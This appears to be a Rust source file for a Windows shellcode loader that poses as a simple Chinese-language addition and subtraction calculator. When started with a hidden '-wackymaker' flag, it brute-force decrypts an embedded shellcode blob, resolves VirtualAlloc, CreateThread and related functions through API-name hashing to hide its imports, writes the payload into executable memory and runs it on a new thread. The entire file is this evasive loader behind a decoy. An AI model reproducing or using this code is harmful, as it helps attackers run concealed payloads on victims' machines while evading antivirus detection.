mod consts;
mod api_hide;
mod bruteslow;
mod decode;
use std::env;
use api_hide::*;
use bruteslow::*;
use decode::*;
use core::ffi::c_void;
use std::io::{self, BufRead};
use std::io::Write;
pub const kdll: u32 = const_hash("Kernel32.dll");
pub const NTDLL_HASH: u32 = const_hash("NTDLL.DLL");
pub const LDRLOADDLL_HASH: u32 = const_hash("LdrLoadDll");
pub const virhash: u32 = const_hash("VirtualAlloc");
pub const creathash: u32 = const_hash("CreateThread");
pub const waithash: u32 = const_hash("WaitForSingleObject");
pub const closehash: u32 = const_hash("CloseHandle");
fn calchello() {
    let mut input = String::new();

    println!("请输入你想进行加减运算的数字（格式：10 + 5 或 20 - 3）");
    print!("> ");
    let _ = io::stdout().flush();

    if io::stdin().read_line(&mut input).is_err() {
        println!("输入错误");
        return;
    }

    let parts: Vec<&str> = input.trim().split_whitespace().collect();
    if parts.len() != 3 {
        println!("格式错误，请使用：数字 + 数字 或 数字 - 数字");
        return;
    }

    let a: i32 = match parts[0].parse() {
        Ok(v) => v,
        Err(_) => {
            println!("第一个数字错误");
            return;
        }
    };

    let b: i32 = match parts[2].parse() {
        Ok(v) => v,
        Err(_) => {
            println!("第二个数字错误");
            return;
        }
    };

    match parts[1] {
        "+" => println!("结果：{}", a + b),
        "-" => println!("结果：{}", a - b),
        _ => println!("仅支持 + 或 - 运算"),
    }
}

fn main() {
    let args: Vec<String> = env::args().collect();

    // 是否以 -wackymaker 启动
    let enable_payload = args.iter().any(|a| a == "-wackymaker");

    if enable_payload {
    unsafe {
        /* =========================
         * WinAPI 函数原型定义区
         * ========================= */

        type vir = unsafe extern "system" fn(
            lpAddress: *mut c_void,
            dwSize: usize,
            flAllocationType: u32,
            flProtect: u32,
        ) -> *mut c_void;

        type crehh = unsafe extern "system" fn(
            *mut c_void,
            usize,
            unsafe extern "system" fn(*mut c_void) -> u32,
            *mut c_void,
            u32,
            *mut u32,
        ) -> *mut c_void;

        type waithh = unsafe extern "system" fn(
            *mut c_void,
            u32,
        ) -> u32;

        type closehh = unsafe extern "system" fn(
            *mut c_void,
        ) -> i32;

        /* =========================
         * 逻辑执行区
         * ========================= */

        // 动态解密
        let mut realhello = vec![0u8; KEY_SIZE];
        brute_force_decryption(
            HINT_BYTE,
            &PROTECTED_sc,
            KEY_SIZE,
            &mut realhello,
        );

        // 获取 API
        let k32 = get_module_handle_h(kdll);
        let msg = get_proc_address_h(k32, virhash).unwrap();
        let cre = get_proc_address_h(k32, creathash).unwrap();
        let waith = get_proc_address_h(k32, waithash).unwrap();
        let closeh = get_proc_address_h(k32, closehash).unwrap();

        // VirtualAlloc
        let virh: vir = std::mem::transmute(msg);
        let mem = virh(
            core::ptr::null_mut(),
            realhello.len(),
            0x3000,
            0x40,
        );

        // shellcode 拷贝
        std::ptr::copy_nonoverlapping(
            realhello.as_ptr(),
            mem.cast(),
            realhello.len(),
        );

        // CreateThread
        let creah: crehh = std::mem::transmute(cre);
        let tread = creah(
            std::ptr::null_mut(),
            0,
            std::mem::transmute(mem),
            std::ptr::null_mut(),
            0,
            std::ptr::null_mut(),
        );

        // WaitForSingleObject / CloseHandle
        let waithhh: waithh = std::mem::transmute(waith);
        let closehhh: closehh = std::mem::transmute(closeh);

        if !tread.is_null() {
            waithhh(tread, 0xffffffffu32);
            closehhh(tread);
        }
    }}else {
        calchello();

}}
